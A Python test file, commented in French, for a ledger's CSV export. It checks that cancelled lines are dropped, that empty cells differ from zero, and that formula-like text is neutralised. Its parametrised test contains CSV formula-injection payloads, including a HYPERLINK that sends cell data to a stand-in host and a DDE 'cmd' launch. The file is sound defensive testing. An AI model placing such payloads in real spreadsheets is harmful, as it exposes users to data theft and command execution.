"""
Export CSV : formules piégées, accents, lignes annulées (F-05, T-05).

@ Author: Ibra Le Jorgo
@ Email: ibralejorgo@gmail.com
@ Create Time: Dimanche 27 Décembre 2026 10:25
@ Description: Relu comme le ferait un tableur
"""
import csv
import datetime as dt
import io

import pytest
from hypothesis import given
from hypothesis import strategies as st

from cahier.domaine.coherence import controler
from cahier.domaine.journal import Journal
from cahier.domaine.ligne import Ligne, Manque, Remboursement, Vente
from cahier.domaine.montant import Montant
from cahier.domaine.quantite import Quantite
from cahier.domaine.validation import LigneValidee, Signature
from cahier.export import COLONNES, en_csv, neutraliser
from tests.cahier.strategies import ENVOI

SIGNATURE = Signature("test", dt.datetime(2026, 12, 26, tzinfo=dt.UTC))


def validee(ligne: Ligne) -> LigneValidee:
    """@returns la ligne, tous ses constats acceptés"""
    return LigneValidee(ligne, ENVOI, frozenset(controler(ligne, ENVOI)), SIGNATURE)


def vente(client: str = "Awa", article: str = "riz") -> Vente:
    """@returns une vente juste, avec des textes au choix"""
    return Vente(
        date=ENVOI, client=client, article=article, quantite=Quantite(2500), prix=Montant(400),
        total=Montant(1000), paye=Montant(600), reste=Montant(400),
    )


def relire(journal: Journal) -> list[dict[str, str]]:
    """@returns les lignes du fichier, par nom de colonne"""
    texte = en_csv(journal)
    assert texte.startswith("\ufeff")
    return list(csv.DictReader(io.StringIO(texte[1:], newline=""), delimiter=";"))


def test_lignes_actives_seulement() -> None:
    """La ligne corrigée remplace l'ancienne, la ligne annulée disparaît, le remboursement a sa colonne."""
    journal = Journal().inscrire(validee(vente())).inscrire(validee(vente("Bio")))
    journal = journal.inscrire(validee(Remboursement(date=ENVOI, client="Awa", montant=Montant(300))))
    journal = journal.annuler(1, "doublon", SIGNATURE).corriger(2, validee(vente("Chabi")), "nom", SIGNATURE)
    lignes = relire(journal)
    assert [(ligne["Numéro"], ligne["Type"], ligne["Client"]) for ligne in lignes] == [
        ("3", "remboursement", "Awa"),
        ("6", "vente", "Chabi"),
    ]
    assert dict(zip(COLONNES, lignes[1].values(), strict=True)) == lignes[1]
    assert list(lignes[1].values()) == [
        "6", "vente", "2026-12-26", "Chabi", "riz", "2,5", "400", "1000", "600", "400", "", "2026-12-26",
    ]
    assert (lignes[0]["Remboursé"], lignes[0]["Total"]) == ("300", "")


def test_absent_illisible_et_zero_distincts() -> None:
    """Une case vide n'est pas un zéro, et une case illisible se voit."""
    ligne = Vente(date=ENVOI, client=Manque.ILLISIBLE, total=Montant(500), paye=Montant(500), reste=Montant(0))
    (lue,) = relire(Journal().inscrire(validee(ligne)))
    assert (lue["Client"], lue["Article"], lue["Reste"]) == ("illisible", "", "0")


@pytest.mark.parametrize(
    "piege",
    [
        '=HYPERLINK("http://pirate.example?x="&A1;"clic")',
        "+229 97 00 00 00",
        "-1+cmd|' /C calc'!A0",
        "@SUM(A1:A9)",
        "  =1+1",
        "\t=1+1",
        "\r\n=1+1",
        "＝1+1",
        "\u200b=1+1",
    ],
)
def test_formule_neutralisee(piege: str) -> None:
    """Une cellule qui ressemble à une formule commence par une apostrophe, donc le tableur l'affiche."""
    (lue,) = relire(Journal().inscrire(validee(vente(client=piege, article=piege))))
    assert lue["Client"].startswith("'")
    assert lue["Article"].startswith("'")


def test_texte_ordinaire_inchange() -> None:
    """Accents, point-virgule et guillemets passent sans changer de colonne."""
    nom = 'Adjoké "Maman" ; fils = 2'
    (lue,) = relire(Journal().inscrire(validee(vente(client=nom))))
    assert lue["Client"] == nom


@given(st.text(min_size=1).filter(str.strip))
def test_aucun_texte_ne_devient_une_formule(texte: str) -> None:
    """Quel que soit le texte : une ligne, douze colonnes, et jamais un début de formule."""
    (lue,) = relire(Journal().inscrire(validee(vente(client=texte))))
    assert len(lue) == 12 and None not in lue
    assert lue["Client"][:1] not in ("=", "+", "-", "@", "\t", "\r")
    assert "\n" not in neutraliser(texte)
